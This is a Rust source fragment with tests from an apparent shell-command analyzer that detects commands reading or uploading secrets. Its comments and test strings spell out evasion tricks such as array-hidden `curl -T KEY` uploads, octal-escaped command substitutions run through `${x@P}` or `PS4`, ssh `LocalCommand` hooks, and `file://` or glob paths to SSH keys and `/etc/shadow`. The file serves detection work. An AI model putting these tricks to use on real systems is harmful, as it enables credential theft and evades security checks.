    let assignments = array_assignments(segment);
    if assignments.iter().all(|assignment| assignment.unread) {
        return std::borrow::Cow::Borrowed(segment);
    }
    let mut bytes = segment.as_bytes().to_vec();
    // A member holding a substitution runs it: that list is read as
    // written.
    for assignment in assignments.iter().filter(|assignment| !assignment.unread) {
        bytes[assignment.members.clone()]
            .iter_mut()
            .filter(|byte| **byte != b'\n')
            .for_each(|byte| *byte = b' ');
    }
    // Only ASCII bytes became spaces, and each run replaced ran between
    // two ASCII parentheses, so the text is still UTF-8.
    String::from_utf8(bytes)
        .map(std::borrow::Cow::Owned)
        .unwrap_or(std::borrow::Cow::Borrowed(segment))
}

/// PURE. `line` with each use of an array the line assigns replaced by the
/// members it gives, as written: `"${K[@]}"` and `${K[*]}` by all of them,
/// `${K[2]}` by the third, and `$K` or `${K}` by the first, as the shell
/// expands them. The option a member is to its program then stands beside
/// it: `K=(-i KEY); ssh "${K[@]}" host` signs in with the key, and
/// `K=(-T KEY); curl "${K[@]}" URL` uploads it. `None` when the line uses
/// no such array. An array whose members are decided at run time, or a
/// name the line also sets to a plain value, is left as written.
pub(super) fn with_arrays_expanded(line: &str) -> Option<String> {
    if !line.contains("=(") || !line.contains('$') {
        return None;
    }
    let mut arrays: std::collections::HashMap<&str, Option<Vec<String>>> =
        std::collections::HashMap::new();
    for assignment in array_assignments(line) {
        // A member keeps the `$NAME` it holds: the line's own assignments
        // are read into it after ([`super::assignment_readings`]).
        let members = (!assignment.unread).then(|| member_words(&line[assignment.members.clone()]));
        let entry = arrays.entry(assignment.name).or_insert(Some(Vec::new()));
        match (entry.as_mut(), members) {
            (Some(held), Some(members)) => {
                if !assignment.append {
                    held.clear();
                }
                held.extend(members);
            }
            _ => *entry = None,
        }
    }
    // A name also given a plain value holds that value at some point.
    for (name, held) in arrays.iter_mut() {
        let plain = format!("{name}=");
        let plain_too = line.match_indices(&plain).any(|(at, _)| {
            let starts_a_word = line[..at]
                .chars()
                .next_back()
                .is_none_or(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|' | '('));
            starts_a_word && !line[at + plain.len()..].starts_with('(')
        });
        if plain_too {
            *held = None;
        }
    }
    let arrays: std::collections::HashMap<&str, Vec<String>> = arrays
        .into_iter()
        .filter_map(|(name, held)| held.map(|held| (name, held)))
        .collect();
    if arrays.is_empty() {
        return None;
    }
    let limit = line.len().saturating_mul(8).saturating_add(4096);
    let mut out = String::with_capacity(line.len());
    let mut changed = false;
    let mut rest = line;
    let mut single = false;
    let mut double = false;
    while let Some(c) = rest.chars().next() {
        if single {
            single = c != '\'';
            out.push(c);
            rest = &rest[c.len_utf8()..];
            continue;
        }
        if c == '\\' {
            let taken = rest.chars().take(2).map(char::len_utf8).sum::<usize>();
            out.push_str(&rest[..taken]);
            rest = &rest[taken..];
            continue;
        }
        // A use quoted on its own (`"${K[@]}"`, `"$K"`) is the members as
        // words; inside a longer quoted word it is left as written.
        if c == '"' && !double {
            if let Some((value, taken)) = array_use(&rest[1..], &arrays)
                .filter(|(_, taken)| rest[1 + taken..].starts_with('"'))
            {
                out.push_str(&value);
                rest = &rest[taken + 2..];
                changed = true;
                continue;
            }
        }
        if c == '$' && !double {
            if let Some((value, taken)) = array_use(rest, &arrays) {
                out.push_str(&value);
                rest = &rest[taken..];
                changed = true;
                continue;
            }
        }
        match c {
            '\'' if !double => single = true,
            '"' => double = !double,
            _ => {}
        }
        out.push(c);
        rest = &rest[c.len_utf8()..];
        if out.len() > limit {
            return None;
        }
    }
    (changed && out.len() <= limit).then_some(out)
}

/// The value a use of an array at the start of `text` gives
/// ([`with_arrays_expanded`]), and how many bytes the use took.
fn array_use(
    text: &str,
    arrays: &std::collections::HashMap<&str, Vec<String>>,
) -> Option<(String, usize)> {
    let after = text.strip_prefix('$')?;
    let name_len = |text: &str| {
        text.bytes()
            .take_while(|b| b.is_ascii_alphanumeric() || *b == b'_')
            .count()
    };
    if let Some(braced) = after.strip_prefix('{') {
        let end = name_len(braced);
        let members = arrays.get(&braced[..end])?;
        let tail = &braced[end..];
        let (value, used) = if tail.starts_with('}') {
            (members.first().cloned().unwrap_or_default(), 1)
        } else if tail.starts_with("[@]}") || tail.starts_with("[*]}") {
            (members.join(" "), 4)
        } else {
            let index = tail.strip_prefix('[')?;
            let digits = index.bytes().take_while(u8::is_ascii_digit).count();
            if digits == 0 || !index[digits..].starts_with("]}") {
                return None;
            }
            let at: usize = index[..digits].parse().ok()?;
            (members.get(at).cloned().unwrap_or_default(), digits + 3)
        };
        return Some((value, 2 + end + used));
    }
    let end = name_len(after);
    let members = arrays.get(&after[..end])?;
    Some((members.first().cloned().unwrap_or_default(), 1 + end))
}

/// Programs that read a here-document as their code (an interpreter), or
/// write it out as data (`cat`, `tee`): no line of the body is a command
/// the shell runs. What the code does is read apart, as the shell commands
/// that do the same.
const BODY_IS_NO_SHELL_LINE: &[&str] = &[
    "python",
    "node",
    "nodejs",
    "ruby",
    "perl",
    "php",
    "lua",
    "deno",
    "bun",
    "rscript",
    "osascript",
    "cat",
    "tee",
];

/// PURE. The byte ranges of `line` that are the bodies of here-documents
/// no shell runs as lines: the program the here-document is written after
/// is one of [`BODY_IS_NO_SHELL_LINE`] (`python3 - <<'E'`, `cat > f.py
/// <<'E'`), no pipe on its line hands what `cat` or `tee` prints on, and,
/// where the shell expands the body (`<<E`), it holds no substitution the
/// shell would run. Read by the shell's quoting over the whole line: an
/// opener inside a quote or a comment opens nothing.
///
/// Measured 2026-12-04: `KEY = os.path.expanduser("~/.ssh/id_...")` in a
/// Python script written by `cat` read as the program `KEY` handed the key.
pub(super) fn bodies_no_shell_runs(line: &str) -> Vec<std::ops::Range<usize>> {
    if !line.contains("<<") {
        return Vec::new();
    }
    let bytes = line.as_bytes();
    let mut bodies = Vec::new();
    // Each opener of the current line: delimiter, `<<-`, no shell runs it,
    // the shell expands it.
    let mut pending: Vec<(String, bool, bool, bool)> = Vec::new();
    let (mut single, mut double) = (false, false);
    let mut line_start = 0;
    let mut at = 0;
    while at < bytes.len() {
        let byte = bytes[at];
        if single {
            single = byte != b'\'';
            at += 1;
            continue;
        }
        if double {
            match byte {
                b'\\' => at += 1,
                b'"' => double = false,
                _ => {}
            }
            at += 1;
            continue;
        }
        let word_start = at == 0
            || bytes[at - 1].is_ascii_whitespace()
            || matches!(bytes[at - 1], b';' | b'&' | b'|' | b'(');
        match byte {
            b'\\' => at += 1,
            b'\'' => single = true,
            b'"' => double = true,
            b'#' if word_start => {
                while at + 1 < bytes.len() && bytes[at + 1] != b'\n' {
                    at += 1;
                }
            }
            b'<' if bytes.get(at + 1) == Some(&b'<')
                && bytes.get(at + 2) != Some(&b'<')
                && (at == 0 || bytes[at - 1] != b'<') =>
            {
                let Some((delimiter, strip_tabs, quoted, end)) = heredoc_opener(line, at) else {
                    at += 2;
                    continue;
                };
                let owner = heredoc_owner_program(&line[line_start..at]);
                let rest_of_line = line[end..].split('\n').next().unwrap_or_default();
                let no_shell = owner.as_deref().is_some_and(|program| {
                    BODY_IS_NO_SHELL_LINE.contains(&program)
                        && !(matches!(program, "cat" | "tee") && rest_of_line.contains('|'))
                });
                pending.push((delimiter, strip_tabs, no_shell, !quoted));
                at = end;
                continue;
            }
            b'\n' => {
                at += 1;
                for (delimiter, strip_tabs, no_shell, expands) in pending.drain(..) {
                    let start = at;
                    let mut end = bytes.len();
                    while at < bytes.len() {
                        let next = line[at..].find('\n').map_or(bytes.len(), |n| at + n);
                        let text = &line[at..next];
                        let text = if strip_tabs {
                            text.trim_start_matches('\t')
                        } else {
                            text
                        };
                        let this_line = at;
                        at = (next + 1).min(bytes.len());
                        if text == delimiter {
                            end = this_line;
                            break;
                        }
                    }
                    let body = &line[start..end.max(start)];
                    if no_shell && !(expands && body.contains(['$', '`'])) {
                        bodies.push(start..end.max(start));
                    }
                }
                line_start = at;
                continue;
            }
            _ => {}
        }
        at += 1;
    }
    bodies
}

/// The here-document opener at byte `at` of `line` (`<<`, `<<-`, then the
/// delimiter word): the delimiter as the shell compares it, whether tabs
/// are stripped, whether any part of it was quoted, and where it ends.
fn heredoc_opener(line: &str, at: usize) -> Option<(String, bool, bool, usize)> {
    let bytes = line.as_bytes();
    let mut index = at + 2;
    let strip_tabs = bytes.get(index) == Some(&b'-');
    if strip_tabs {
        index += 1;
    }
    while bytes.get(index).is_some_and(|b| *b == b' ' || *b == b'\t') {
        index += 1;
    }
    let mut delimiter = String::new();
    let mut quoted = false;
    while let Some(&byte) = bytes.get(index) {
        match byte {
            b'\'' | b'"' => {
                quoted = true;
                let close = line[index + 1..].find(byte as char)? + index + 1;
                delimiter.push_str(&line[index + 1..close]);
                index = close + 1;
            }
            b'\\' => {
                quoted = true;
                let next = line[index + 1..].chars().next()?;
                delimiter.push(next);
                index += 1 + next.len_utf8();
            }
            b if b.is_ascii_whitespace() || b";&|<>()".contains(&b) => break,
            _ => {
                let next = line[index..].chars().next()?;
                delimiter.push(next);
                index += next.len_utf8();
            }
        }
    }
    (!delimiter.is_empty()).then_some((delimiter, strip_tabs, quoted, index))
}

/// The program of the command a here-document opener is written after:
/// the last command of `before` (the text of its line up to the opener),
/// named by its interpreter family (`python3.12` is `python`).
fn heredoc_owner_program(before: &str) -> Option<String> {
    let segment = shell_command_segments(before).into_iter().last()?;
    let words = shell_tokens_with_braces(segment);
    let program = token_basename(&words[effective_command_index(&words)?]).to_ascii_lowercase();
    let family = program.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    Some(family.to_string())
}

/// The file an input redirection word names: `Some("")` for `<` or `0<`
/// (the file is the next word), the rest for a glued one (`<KEY`). Not a
/// here-document (`<<`), a here-string (`<<<`), a process substitution
/// (`<(`) or `<>`/`<&`.
fn input_redirection(word: &str) -> Option<&str> {
    let rest = word.trim_start_matches(|c: char| c.is_ascii_digit());
    let after = rest.strip_prefix('<')?;
    if after.starts_with(['<', '(', '>', '&']) {
        return None;
    }
    Some(after)
}

/// Whether `line` turns the shell's tracing on: `set -x` (or a letter
/// group holding `x`), `set -o xtrace`, a shell started with `-x`, the line
/// a shell is handed with `-c` doing any of those (`bash -c 'set -x;
/// ...'`, which inherits the `PS4` the outer line sets or exports), or
/// `SHELLOPTS` naming `xtrace`. Under tracing the shell expands `PS4`
/// before each command it runs.
fn turns_tracing_on(line: &str) -> bool {
    turns_tracing_on_at(line, 0)
}

/// [`turns_tracing_on`], `depth` shells' `-c` lines in.
fn turns_tracing_on_at(line: &str, depth: u8) -> bool {
    if line.contains("xtrace") {
        return true;
    }
    shell_command_segments(line).iter().any(|segment| {
        let words = shell_tokens_with_braces(segment);
        let Some(at) = effective_command_index(&words) else {
            return false;
        };
        let program = token_basename(&words[at]).to_ascii_lowercase();
        let shell = matches!(
            program.as_str(),
            "set" | "bash" | "sh" | "dash" | "zsh" | "ksh" | "mksh" | "ash"
        );
        let letters = |word: &str, letter: char| {
            word.strip_prefix('-').is_some_and(|letters| {
                !letters.starts_with('-')
                    && letters.contains(letter)
                    && letters.chars().all(|c| c.is_ascii_alphabetic())
            })
        };
        if !shell {
            return false;
        }
        if words[at + 1..].iter().any(|word| letters(word, 'x')) {
            return true;
        }
        // The line a shell is handed with `-c`: the first word after the
        // options.
        program != "set"
            && depth < 3
            && words[at + 1..]
                .iter()
                .position(|word| letters(word, 'c'))
                .and_then(|c| {
                    words[at + 2 + c..]
                        .iter()
                        .find(|word| !word.starts_with('-'))
                })
                .is_some_and(|handed| turns_tracing_on_at(handed, depth + 1))
    })
}

/// The length of the parameter's name at the start of `text`: a variable's
/// name, the digits of a positional parameter, or `@` or `*`.
fn parameter_name_length(text: &str) -> usize {
    match text.as_bytes().first() {
        Some(b'@' | b'*') => 1,
        Some(first) if first.is_ascii_digit() => {
            text.bytes().take_while(u8::is_ascii_digit).count()
        }
        _ => text
            .bytes()
            .take_while(|b| b.is_ascii_alphanumeric() || *b == b'_')
            .count(),
    }
}

/// Whether `name` is a positional parameter (`1`, `@`, `*`): its values are
/// the words a call of a function, `set --` or a shell's line hands it.
fn is_positional(name: &str) -> bool {
    matches!(name, "@" | "*") || (!name.is_empty() && name.bytes().all(|b| b.is_ascii_digit()))
}

/// PURE. A prompt string's text as the shell decodes it before it expands
/// it (`${NAME@P}`, `PS4`): each `\` and three octal digits is the byte
/// they spell, the ninth bit dropped (`\044` and `\444` are `$`, `\140` a
/// backtick), fewer digits only where the text ends there, and `\\` one
/// backslash. Every other escape is left as written. Measured 2026-12-21
/// with bash 5.2.21: `x='\044(echo A)'; echo "${x@P}"` runs `echo A`,
/// `\444(` does as well, `\44(` and `\\044(` do not.
pub(crate) fn prompt_string_decoded(value: &str) -> Cow<'_, str> {
    if !value.contains('\\') {
        return Cow::Borrowed(value);
    }
    let bytes = value.as_bytes();
    let mut out = String::with_capacity(value.len());
    let mut at = 0;
    while at < bytes.len() {
        if bytes[at] != b'\\' {
            let next = value[at..]
                .find('\\')
                .map_or(bytes.len(), |found| at + found);
            out.push_str(&value[at..next]);
            at = next;
            continue;
        }
        let digits = &bytes[at + 1..bytes.len().min(at + 4)];
        if !digits.is_empty() && digits.iter().all(|b| (b'0'..=b'7').contains(b)) {
            let code = digits
                .iter()
                .fold(0u32, |code, digit| code * 8 + u32::from(digit - b'0'));
            out.push(char::from((code & 0xff) as u8));
            at += 1 + digits.len();
        } else if bytes.get(at + 1) == Some(&b'\\') {
            out.push('\\');
            at += 2;
        } else {
            out.push('\\');
            at += 1;
        }
    }
    Cow::Owned(out)
}

/// PURE. The names `line` expands as a prompt string (`${NAME@P}`,
/// `${NAME[i]@P}`, a positional `${1@P}` or `${@@P}`), wherever they
/// stand: the shell runs each command substitution of the value then, as
/// it does for `PS4`. For an indirect expansion (`${!REF@P}`) the name is
/// `REF`, whose value names the one expanded ([`prompt_values`] follows
/// it). Quotes are not followed, so a line handed to a shell (`bash -c
/// 'echo "${x@P}"'`) is read too.
fn prompt_expanded_names(line: &str) -> Vec<&str> {
    let mut names: Vec<&str> = Vec::new();
    let mut rest = line;
    while let Some(at) = rest.find("${") {
        let after = &rest[at + 2..];
        rest = after;
        let after = after.strip_prefix('!').unwrap_or(after);
        let end = parameter_name_length(after);
        if end == 0 {
            continue;
        }
        let name = &after[..end];
        let mut tail = &after[end..];
        if let Some(subscript) = tail.strip_prefix('[') {
            let Some(close) = subscript.find(']') else {
                continue;
            };
            tail = &subscript[close + 1..];
        }
        if tail.starts_with("@P}") && !names.contains(&name) {
            names.push(name);
        }
    }
    names
}

/// The value a word of a command gives `name` (`NAME=VALUE`,
/// `NAME+=VALUE`, an array member `NAME[i]=VALUE`), as the shell hands it
/// over, and whether it appends (`+=`).
fn value_given<'a>(word: &'a str, name: &str) -> Option<(&'a str, bool)> {
    let mut rest = word.strip_prefix(name)?;
    if let Some(subscript) = rest.strip_prefix('[') {
        rest = &subscript[subscript.find(']')? + 1..];
    }
    rest.strip_prefix('=')
        .map(|value| (value, false))
        .or_else(|| rest.strip_prefix("+=").map(|value| (value, true)))
}

/// PURE. The values the words give `name`, in order, as the shell holds
/// them: each one set, and each `NAME+=V` joined to the value before it
/// (`x='$('; x+='curl ...)'` holds `$(curl ...)`), the piece itself kept
/// too. With no value before it in the words, a piece stands alone.
fn values_given(words: &[String], name: &str) -> Vec<String> {
    let mut values = Vec::new();
    let mut held: Option<String> = None;
    for (value, appends) in words.iter().filter_map(|word| value_given(word, name)) {
        match (&mut held, appends) {
            (Some(before), true) => {
                before.push_str(value);
                values.push(value.to_string());
            }
            (slot, _) => *slot = Some(value.to_string()),
        }
        if let Some(now) = &held {
            values.push(now.clone());
        }
    }
    values
}

/// The name a value refers to when the shell reads it as a name: an
/// indirect expansion (`${!REF@P}` with `REF=x`) and a reference
/// (`declare -n REF=x`) expand `x`. An array member's subscript
/// (`a[0]`) is left out.
fn name_referred_to(value: &str) -> Option<&str> {
    let name = value.split('[').next().unwrap_or(value);
    let mut chars = name.chars();
    let first = chars.next()?;
    ((first == '_' || first.is_ascii_alphabetic())
        && chars.all(|c| c == '_' || c.is_ascii_alphanumeric()))
    .then_some(name)
}

/// The names a value expands where the shell reads it (`$NAME`,
/// `${NAME}`, `${NAME:-...}`, `${!NAME}`, `$1`, `${@}`): `x="$y"` gives
/// `x` what `y` holds. Quotes are not followed, so a name in single quotes
/// is taken too.
fn names_expanded_in(value: &str) -> Vec<&str> {
    let mut names = Vec::new();
    let mut rest = value;
    while let Some(at) = rest.find('$') {
        let after = &rest[at + 1..];
        rest = after;
        let after = match after.strip_prefix('{') {
            Some(inner) => inner.strip_prefix(['!', '#']).unwrap_or(inner),
            None => after,
        };
        let end = parameter_name_length(after);
        if end > 0 {
            names.push(&after[..end]);
        }
    }
    names
}

/// The most names [`prompt_values`] follows through the values that refer
/// to them.
const MAX_PROMPT_NAMES: usize = 64;

/// The values `line` gives the names it expands as a prompt string
/// ([`prompt_expanded_names`]), in every way it shows: an assignment
/// (`x='$(...)'`, `export x=...`, `a[0]=...`), each member of an array it
/// assigns (`a=('$(...)' b)`, `declare -a a=(...)`), and for a positional
/// parameter (`${1@P}`) every word of the line as `written`, any of which a
/// call, `set --` or a shell's line may hand it: the reading of `line` may
/// have put aside as printed text the words a function that prints its
/// values is called with (`f() { echo "${1@P}"; }; f '$(...)'`). Where a
/// value refers to another name
/// its values are followed too: a value that is a name (`r=x; echo
/// "${!r@P}"`, `declare -n r=x`), one that expands a name (`x="$y"` holds
/// what `y` holds), and one that, once decoded, expands a name as a prompt
/// string itself (`x='${y\100P}'`).
fn prompt_values(line: &str, written: &str, expanded: Vec<&str>) -> Vec<String> {
    if expanded.is_empty() {
        return Vec::new();
    }
    let mut names: Vec<String> = expanded.into_iter().map(str::to_string).collect();
    let words_of = |line: &str| -> Vec<String> {
        shell_command_segments(line)
            .into_iter()
            .flat_map(shell_tokens_with_braces)
            .collect()
    };
    let words = words_of(line);
    let arrays = array_assignments(line);
    let mut values = Vec::new();
    let mut every_word_taken = false;
    let mut next = 0;
    while next < names.len() {
        let name = names[next].clone();
        next += 1;
        let mut given: Vec<String> = Vec::new();
        if is_positional(&name) {
            if every_word_taken {
                continue;
            }
            every_word_taken = true;
            given.extend(words_of(written));
        } else {
            given.extend(values_given(&words, &name));
            for array in arrays.iter().filter(|array| array.name == name) {
                given.extend(shell_tokens_with_braces(&line[array.members.clone()]));
            }
        }
        for value in &given {
            let decoded = prompt_string_decoded(value);
            let referred = name_referred_to(value)
                .into_iter()
                .chain(names_expanded_in(value))
                .chain(prompt_expanded_names(&decoded));
            for referred in referred {
                if names.len() < MAX_PROMPT_NAMES && !names.iter().any(|known| known == referred) {
                    names.push(referred.to_string());
                }
            }
        }
        values.extend(given);
    }
    values
}

/// The code a value runs where the shell expands it as a prompt string,
/// read once the prompt string is decoded ([`prompt_string_decoded`]): the
/// body of each command substitution not inside another, and of each
/// backtick substitution.
fn code_in_prompt_value(value: &str) -> Vec<String> {
    let value = prompt_string_decoded(value);
    let mut code: Vec<String> = top_level_substitutions(&value)
        .into_iter()
        .map(str::to_string)
        .collect();
    code.extend(value.split('`').skip(1).step_by(2).map(str::to_string));
    code
}

/// PURE. The command lines `line` has run later on this host, each to be
/// read as a line of its own: the commands an ssh client runs from its
/// `-o` settings (`LocalCommand`, `ProxyCommand`, `KnownHostsCommand`,
/// `Match exec`), the remote shell `rsync -e` runs, and each command
/// substitution of a value the shell expands as a prompt string
/// ([`prompt_values`], [`code_in_prompt_value`]): a value of a name the
/// line expands so ([`prompt_expanded_names`]), and, where the line turns
/// tracing on ([`turns_tracing_on`]), a value it gives `PS4`. `line` is a
/// reading of the line as `written`.
pub(crate) fn lines_run_later(line: &str, written: &str) -> Vec<String> {
    // Asked of every line a read is looked for in: only a line that names
    // `PS4`, expands a prompt string, or names a program that runs such a
    // line is read further.
    let lower = line.to_ascii_lowercase();
    let mut prompted = if line.contains("@P}") {
        prompt_expanded_names(line)
    } else {
        Vec::new()
    };
    let traced_prompt = line.contains("PS4");
    if !traced_prompt
        && prompted.is_empty()
        && !["ssh", "scp", "sftp", "slogin", "rsync"]
            .iter()
            .any(|program| lower.contains(program))
    {
        return Vec::new();
    }
    // Under tracing the shell expands `PS4` as a prompt string before each
    // command it runs.
    if traced_prompt && !prompted.contains(&"PS4") && turns_tracing_on(line) {
        prompted.push("PS4");
    }
    let mut lines: Vec<String> = prompt_values(line, written, prompted)
        .iter()
        .flat_map(|value| code_in_prompt_value(value))
        .collect();
    for segment in shell_command_segments(line) {
        for command in client_commands(segment) {
            // The remote shell of an `rsync` is an ssh client with commands of
            // its own: given here too, so they are read as near as an ssh
            // line's own are, and a script they run is read.
            let own = shell_command_segments(&command)
                .into_iter()
                .flat_map(client_commands)
                .collect::<Vec<_>>();
            lines.push(command);
            lines.extend(own);
        }
    }
    lines
}

/// The command lines the step `segment` has an ssh client run on this host
/// from its options, and the remote shell of an `rsync`.
fn client_commands(segment: &str) -> Vec<String> {
    let words = shell_tokens_with_braces(segment);
    let Some(at) = super::launched_command_index(&words) else {
        return Vec::new();
    };
    let program = super::program_name(&words[at]);
    let arguments: Vec<&str> = words[at + 1..].iter().map(String::as_str).collect();
    super::program_places::ssh_local_commands(&program, &arguments)
        .into_iter()
        .chain(super::program_places::rsync_remote_shell(
            &program, &arguments,
        ))
        .map(str::to_string)
        .collect()
}

/// `line` with each step that has an ssh client run commands on this host
/// ([`client_commands`]) written as those commands: they run where the step
/// stands, after the steps before it. `None` when it has none. Shorter than
/// `line`, so a reading that asks again ends.
pub(super) fn client_commands_in_place(line: &str) -> Option<String> {
    if !["ssh", "scp", "sftp", "slogin", "rsync"]
        .iter()
        .any(|program| line.contains(program))
    {
        return None;
    }
    let mut out = String::new();
    let mut from = 0usize;
    for segment in shell_command_segments(line) {
        let commands = client_commands(segment);
        let at = segment.as_ptr() as usize - line.as_ptr() as usize;
        if commands.is_empty() || at < from {
            continue;
        }
        out.push_str(&line[from..at]);
        out.push_str(&commands.join("; "));
        from = at + segment.len();
    }
    if from == 0 {
        return None;
    }
    out.push_str(&line[from..]);
    (out.len() < line.len()).then_some(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The lines [`lines_run_later`] finds in `line` read as written.
    fn later(line: &str) -> Vec<String> {
        lines_run_later(line, line)
    }

    #[test]
    fn an_array_is_read_where_it_is_used_as_the_shell_expands_it() {
        let cases = [
            (
                "K=(-i k -o a=b); ssh \"${K[@]}\" h",
                "K=(-i k -o a=b); ssh -i k -o a=b h",
            ),
            (
                "K=(-i k -o a=b); ssh ${K[*]} h",
                "K=(-i k -o a=b); ssh -i k -o a=b h",
            ),
            (
                "K=(-i k -o a=b); scp $K f h:",
                "K=(-i k -o a=b); scp -i f h:",
            ),
            (
                "K=(-i k -o a=b); scp \"${K}\" f h:",
                "K=(-i k -o a=b); scp -i f h:",
            ),
            (
                "K=(-i k -o a=b); scp ${K[1]} ${K[9]} f",
                "K=(-i k -o a=b); scp k  f",
            ),
            (
                "K=(-o x); K+=(-i k); ssh \"${K[@]}\" h",
                "K=(-o x); K+=(-i k); ssh -o x -i k h",
            ),
            (
                "K=(-o 'LocalCommand=a b'); ssh \"${K[@]}\" h",
                "K=(-o 'LocalCommand=a b'); ssh -o 'LocalCommand=a b' h",
            ),
        ];
        for (line, expanded) in cases {
            assert_eq!(
                with_arrays_expanded(line).as_deref(),
                Some(expanded),
                "{line}"
            );
        }
    }

    #[test]
    fn an_array_decided_at_run_time_or_used_in_quotes_or_text_is_left() {
        for line in [
            // No array, or no use of one.
            "ssh -i k h",
            "K=(-i k); echo done",
            // Members a substitution gives.
            "K=($(cat list)); ssh \"${K[@]}\" h",
            "K=(`cat list`); ssh \"${K[@]}\" h",
            "K=(\"$(cat list)\"); ssh \"${K[@]}\" h",
            // A name the line also sets to a plain value.
            "K=(-i k); K=-v; ssh $K h",
            // A use inside a longer quoted word, or in single quotes.
            "K=(-i k); echo \"x${K[@]}y\"",
            "K=(-i k); ssh h 'echo $K'",
            // An assignment inside quotes is text.
            "echo \"K=(-i k)\"; ssh $K h",
        ] {
            assert_eq!(with_arrays_expanded(line), None, "{line}");
        }
    }

    #[test]
    fn an_array_assignment_hands_nothing_and_its_members_are_blanked() {
        assert_eq!(array_members_blanked("K=(-i k -o a)"), "K=(         )");
        assert_eq!(array_members_blanked("K+=(-i k)"), "K+=(    )");
        // A list that runs a command is read as written.
        assert_eq!(array_members_blanked("K=(`x k`)"), "K=(`x k`)");
        assert_eq!(array_members_blanked("K=($(x k))"), "K=($(x k))");
        assert_eq!(array_members_blanked("echo 'K=(-i k)'"), "echo 'K=(-i k)'");
        assert_eq!(
            array_members_blanked("K=(a); J=(`x k`)"),
            "K=( ); J=(`x k`)"
        );
    }

    #[test]
    fn cmp_reads_only_when_asked_to_print_the_bytes() {
        let words =
            |line: &str| -> Vec<String> { line.split_whitespace().map(str::to_string).collect() };
        for printing in [
            "-l a b",
            "-b a b",
            "-sl a b",
            "--verbose a b",
            "--print-bytes a b",
            "--v a b",
        ] {
            assert!(cmp_prints_bytes(&words(printing)), "{printing}");
        }
        for quiet in [
            "a b",
            "-s a b",
            "-n 64 a b",
            "--quiet a b",
            "-i 4 a b",
            "-- -l b",
        ] {
            assert!(!cmp_prints_bytes(&words(quiet)), "{quiet}");
        }
    }

    #[test]
    fn a_file_address_names_its_path_in_every_spelling() {
        for (word, path) in [
            ("file:///home/u/.ssh/id_rsa", "/home/u/.ssh/id_rsa"),
            ("file:/home/u/.ssh/id_rsa", "/home/u/.ssh/id_rsa"),
            ("FILE:/root/.ssh/id_ed25519", "/root/.ssh/id_ed25519"),
            ("File://localhost/etc/shadow", "/etc/shadow"),
            ("file://LOCALHOST/etc/shadow", "/etc/shadow"),
            ("file:///home/u/%2essh/id%5frsa", "/home/u/.ssh/id_rsa"),
            ("file:///home/u/proj/a%20b.md", "/home/u/proj/a b.md"),
            ("file:///C:/Users/u/.ssh/id_rsa", "/C:/Users/u/.ssh/id_rsa"),
            ("file://$HOME/.ssh/id_rsa", "$HOME/.ssh/id_rsa"),
        ] {
            assert_eq!(file_url_path(word).as_deref(), Some(path), "{word}");
        }
        // The host `127.0.0.1` is this machine to curl too.
        assert_eq!(
            file_url_path("file://127.0.0.1/home/u/.ssh/id_rsa").as_deref(),
            Some("/home/u/.ssh/id_rsa")
        );
        assert_eq!(
            hard_file_url_in("curl 'file://127.0.0.1/home/u/.ss[h-h]/id_[r-r]sa'"),
            Some("id_rsa")
        );
        // A host named `localhost...` that is another host keeps its name.
        assert_eq!(
            file_url_path("file://localhostx/a").as_deref(),
            Some("localhostx/a")
        );
        assert_eq!(
            file_url_path("file://127.0.0.10/a").as_deref(),
            Some("127.0.0.10/a")
        );
        for word in [
            "/home/u/.ssh/id_rsa",
            "https://h.example/a",
            "file:",
            "file://h:22/a",
            "file:$(cat list)",
            "file:'a b'",
        ] {
            assert_eq!(file_url_path(word), None, "{word}");
        }
        assert_eq!(
            hard_file_url_in("curl -s file:///home/u/%2essh/id%5frsa"),
            Some(".ssh/")
        );
        assert_eq!(
            hard_file_url_in("curl --url=file:///home/u/%2Essh/x"),
            Some(".ssh/")
        );
        assert_eq!(hard_file_url_in("curl file:///tmp/a%20b.md"), None);
    }

    #[test]
    fn a_file_named_by_its_extension_is_a_key_only_where_kept_as_one() {
        for file in [
            "/etc/ssl/private/server.key",
            "/etc/pki/tls/private/host.pem",
            "certs/private/server.pem",
            "/etc/letsencrypt/live/example.com/privkey.pem",
            "~/backup/server-private.key",
            "C:\\certs\\private\\a.pfx",
        ] {
            assert!(in_a_private_key_place(file), "{file}");
            assert!(read_when_handed(".key", file), "{file}");
        }
        for file in [
            "/root/license.key",
            "certs/server.pem",
            "/etc/letsencrypt/live/example.com/fullchain.pem",
            "privatestuff/server.pem",
        ] {
            assert!(!in_a_private_key_place(file), "{file}");
        }
        for path in [".netrc", ".pgpass", ".my.cnf", ".kdbx", ".ssh/"] {
            assert!(read_when_handed(path, "x"), "{path}");
        }
    }

    #[test]
    fn a_private_key_place_or_extension_spelled_as_a_pattern_is_read_as_one() {
        for file in [
            "/etc/ssl/priv*/server.key",
            "/etc/ssl/pr?vate/server.key",
            "/etc/ssl/[p]rivate/server.key",
            "certs/{private,x}/server.pem",
            "/etc/ssl/*/server.key",
            "/etc/pki/tls/*/host.pem",
            "/etc/letsencrypt/live/example.com/pr?vkey.pem",
            "certs/server-priv*.key",
        ] {
            assert!(in_a_private_key_place(file), "{file}");
        }
        for file in [
            "certs/*/server.pem",
            "certs/*.pem",
            "certs/*key*.pem",
            "certs/*ate*.pem",
            "/etc/ssl/certs/*.pem",
            "/etc/*/certs/a.pem",
        ] {
            assert!(!in_a_private_key_place(file), "{file}");
        }
        for (file, path) in [
            ("/etc/ssl/private/server.k?y", ".key"),
            ("~/vault/team.kdb?", ".kdbx"),
            ("~/vault/team.kd[b]x", ".kdbx"),
            ("/etc/ssl/private/*", ".key"),
            ("/etc/ssl/private/server.*", ".key"),
            ("certs/a.p?m", ".pem"),
            ("~/vault/team.{kdbx,txt}", ".kdbx"),
        ] {
            assert_eq!(hard_extension_by_pattern(file), Some(path), "{file}");
            assert_eq!(hard_path_of_file(file), Some(path), "{file}");
        }
        for file in [
            "~/vault/team.k*",
            "~/vault/*",
            "certs/*.p*",
            "build/*.tar.gz",
            "~/proj/*.log",
            "/etc/ssl/private/server.key",
            "/etc/ssl/certs/*.p?m",
            "certs/{cert,chain}.pem",
        ] {
            assert_eq!(hard_extension_by_pattern(file), None, "{file}");
        }
        assert_eq!(brace_words("a{b,c{d,e}}f"), ["abf", "acdf", "acef"]);
        assert_eq!(brace_words("{a}{1..3}"), ["{a}{1..3}"]);
        // Read only where its place says it is a private key.
        assert!(hard_file_in("/etc/ssl/private/server.k?y").is_some());
